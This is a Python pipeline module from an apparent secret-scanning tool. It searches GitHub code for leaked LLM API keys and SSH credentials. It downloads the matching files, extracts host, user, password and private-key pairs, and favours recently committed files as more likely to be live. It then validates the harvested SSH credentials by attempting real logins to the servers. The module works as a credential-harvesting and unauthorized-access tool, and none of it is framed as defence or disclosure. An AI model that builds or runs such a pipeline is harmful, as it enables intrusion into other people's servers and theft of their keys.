"""Pipeline orchestration: search -> extract -> validate -> store.

This is the glue that turns the individual modules into a runnable workflow.
"""

from __future__ import annotations

import logging
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from typing import Iterable

from . import config, extractor, github, ssh, store, validator

log = logging.getLogger(__name__)


def run_search(
    client: github.GitHubClient,
    store: store.Store,
    queries: list[str],
    max_results_per_query: int = 300,
    dry_run: bool = False,
) -> dict[str, int]:
    """Search GitHub for each query, extract candidates, store them as pending.

    Returns a summary dict.
    """
    summary = {"queries": len(queries), "candidates_found": 0, "new_pending": 0}
    for q in queries:
        log.info("Searching: %s", q)
        try:
            items = client.search_code_text_match(q, max_results=max_results_per_query)
        except github.GitHubError as e:
            log.error("Search failed for %r: %s", q, e)
            continue
        found = extractor.extract_from_items(items)
        summary["candidates_found"] += len(found)
        log.info("  -> %d items, %d candidates", len(items), len(found))
        if dry_run:
            continue
        for key, provider in found.items():
            source = ""
            if store.upsert_candidate(key, provider, source):
                summary["new_pending"] += 1
    return summary


def run_validate(
    store: store.Store,
    limit: int = 50,
    workers: int = 4,
    provider: str | None = None,
) -> dict[str, int]:
    """Validate pending keys. Returns a summary of statuses."""
    pending = store.get_pending(limit=limit)
    if provider:
        pending = [r for r in pending if r["provider"] == provider]
    if not pending:
        log.info("No pending keys to validate.")
        return {}

    summary: dict[str, int] = {"validated": 0, "valid": 0, "invalid": 0, "rate_limited": 0, "error": 0}

    def _work(row):
        return validator.validate(row["provider"], row["key"])

    with ThreadPoolExecutor(max_workers=workers) as ex:
        futures = {ex.submit(_work, row): row for row in pending}
        for fut in as_completed(futures):
            row = futures[fut]
            try:
                result = fut.result()
            except Exception as e:  # noqa: BLE001
                log.error("Validation crashed for %s: %s", validator.mask_key(row["key"]), e)
                continue
            store.record_validation(result)
            summary["validated"] += 1
            if result.status in summary:
                summary[result.status] += 1
            log.info(
                "  %s [%s] %s -> %s (%s)",
                result.status.upper(),
                result.provider,
                validator.mask_key(result.key),
                result.detail,
                row["source"][:60] if row["source"] else "",
            )
    return summary


def run_pipeline(
    queries: list[str],
    db_path: str = "data/keys.db",
    max_results_per_query: int = 300,
    validate_limit: int = 50,
    workers: int = 4,
    dry_run: bool = False,
    skip_validate: bool = False,
) -> dict[str, object]:
    """Full pipeline: search, extract, store, then validate."""
    client = github.GitHubClient()
    log.info("Token loaded: %s", config.mask_token(client.token))
    log.info("Rate limit: %s", client.rate_limit().get("resources", {}).get("code_search"))

    with store.Store(db_path) as db:
        search_summary = run_search(client, db, queries, max_results_per_query, dry_run=dry_run)
        log.info("Search summary: %s", search_summary)
        result: dict[str, object] = {"search": search_summary}
        if not dry_run and not skip_validate:
            val_summary = run_validate(db, limit=validate_limit, workers=workers)
            result["validate"] = val_summary
            log.info("Validate summary: %s", val_summary)
        result["stats"] = db.stats()
        log.info("DB stats: %s", result["stats"])
        return result


# ============================================================================
# SSH credential discovery
# ============================================================================

SSH_QUERIES = [
    # sshpass commands: password + user@host on one line (most complete).
    '"sshpass -p"',
    '"sshpass -p" language:shell',
    '"sshpass -p" language:python',
    '"sshpass -p" path:deploy',
    '"sshpass -p" path:script',
    # Env-var style passwords.
    '"SSH_PASSWORD"',
    '"SSH_PASSWORD" filename:.env',
    # Private keys (need full-file fetch; host pairing is best-effort).
    '"BEGIN OPENSSH PRIVATE KEY"',
    '"BEGIN RSA PRIVATE KEY"',
]


def run_ssh_search(
    client: github.GitHubClient,
    db: store.Store,
    queries: list[str] | None = None,
    max_results_per_query: int = 100,
    max_files_to_fetch: int = 400,
    recent_days: int = 0,
    dry_run: bool = False,
) -> dict[str, int]:
    """Search GitHub for SSH credentials, fetch full files, extract, store.

    Unlike the LLM-key pipeline, we must fetch the FULL file content because
    private keys are multi-line and env vars need surrounding context. Search
    fragments alone are not enough.

    ``recent_days`` > 0 filters out repos whose last push is older than N days
    (a heuristic for "still-active" repos, which are more likely to hold live
    credentials). This uses the cheap core API (repo metadata), not search.
    """
    queries = queries or SSH_QUERIES
    summary: dict[str, int] = {
        "queries": len(queries), "items": 0, "files_collected": 0,
        "dropped_by_recency": 0, "files_fetched": 0, "new_creds": 0,
    }

    # Collect unique file references across all queries. The cap is applied
    # AFTER recency filtering, so we collect everything first.
    seen_files: set[str] = set()
    file_refs: list[tuple[str, str, str]] = []  # (repo_full_name, blob_sha, path)

    for q in queries:
        log.info("SSH searching: %s", q)
        try:
            items = client.search_code_text_match(q, max_results=max_results_per_query)
        except github.GitHubError as e:
            log.error("Search failed for %r: %s", q, e)
            continue
        summary["items"] += len(items)
        for it in items:
            repo = it.get("repository", {}).get("full_name", "")
            sha = it.get("sha", "")
            path = it.get("path", "")
            if not repo or not sha:
                continue
            ref = f"{repo}@{sha}"
            if ref in seen_files:
                continue
            seen_files.add(ref)
            file_refs.append((repo, sha, path))

    summary["files_collected"] = len(file_refs)
    log.info("Unique files collected: %d", len(file_refs))

    # Recency filter: use FILE-level last-commit date, not repo-level
    # pushed_at. A repo can be pushed today while its credential file is
    # 4 years old (verified: James4Ever0/notes pushed today, file from 2022).
    # Unknown (fetch failed) files are kept — we don't want to drop them.
    if recent_days > 0:
        cutoff = time.time() - recent_days * 86400
        kept: list[tuple[str, str, str]] = []
        for repo, sha, path in file_refs:
            ts = client.get_file_last_commit_ts(repo, path)
            if ts is None or ts >= cutoff:
                kept.append((repo, sha, path))
        summary["dropped_by_recency"] = len(file_refs) - len(kept)
        log.info("Recency filter (last %d days, file-level): kept %d, dropped %d",
                 recent_days, len(kept), summary["dropped_by_recency"])
        file_refs = kept

    # Cap the number of files we'll actually fetch.
    file_refs = file_refs[:max_files_to_fetch]
    log.info("Files to fetch: %d", len(file_refs))

    if dry_run:
        summary["files_fetched"] = len(file_refs)
        return summary

    # Fetch each file and extract credentials.
    for repo, sha, path in file_refs:
        content = client.fetch_blob(repo, sha)
        if not content:
            continue
        summary["files_fetched"] += 1
        source = f"{repo}/{path}"
        creds = ssh.extract_from_text(content, source=source)
        for cred in creds:
            if db.upsert_ssh_cred(cred):
                summary["new_creds"] += 1

    return summary


def run_ssh_validate(
    db: store.Store,
    limit: int = 50,
    workers: int = 4,
    timeout: int = 8,
) -> dict[str, int]:
    """Validate pending SSH credentials by attempting real connections.

    Note: SSH connections are slower and less predictable than HTTP API calls.
    We keep workers low and timeout short to avoid hanging.
    """
    pending = db.get_pending_ssh(limit=limit)
    if not pending:
        log.info("No pending SSH creds to validate.")
        return {}

    summary: dict[str, int] = {"validated": 0, "valid": 0, "invalid": 0, "error": 0}

    def _work(row):
        from . import ssh as ssh_mod
        cred = ssh_mod.SshCred(
            host=row["host"], port=row["port"], username=row["username"],
            cred_type=row["cred_type"], secret=row["secret"], source=row["source"],
        )
        return ssh_mod.validate(cred, timeout=timeout)

    with ThreadPoolExecutor(max_workers=workers) as ex:
        futures = {ex.submit(_work, row): row for row in pending}
        for fut in as_completed(futures):
            row = futures[fut]
            try:
                cred = fut.result()
            except Exception as e:  # noqa: BLE001
                log.error("SSH validation crashed for %s: %s", row["host"], e)
                continue
            db.record_ssh_validation(cred)
            summary["validated"] += 1
            if cred.status in summary:
                summary[cred.status] += 1
            log.info(
                "  %s [%s] %s@%s:%s -> %s (%s)",
                cred.status.upper(), cred.cred_type, cred.username,
                cred.host, cred.port, cred.status, cred.detail,
            )
    return summary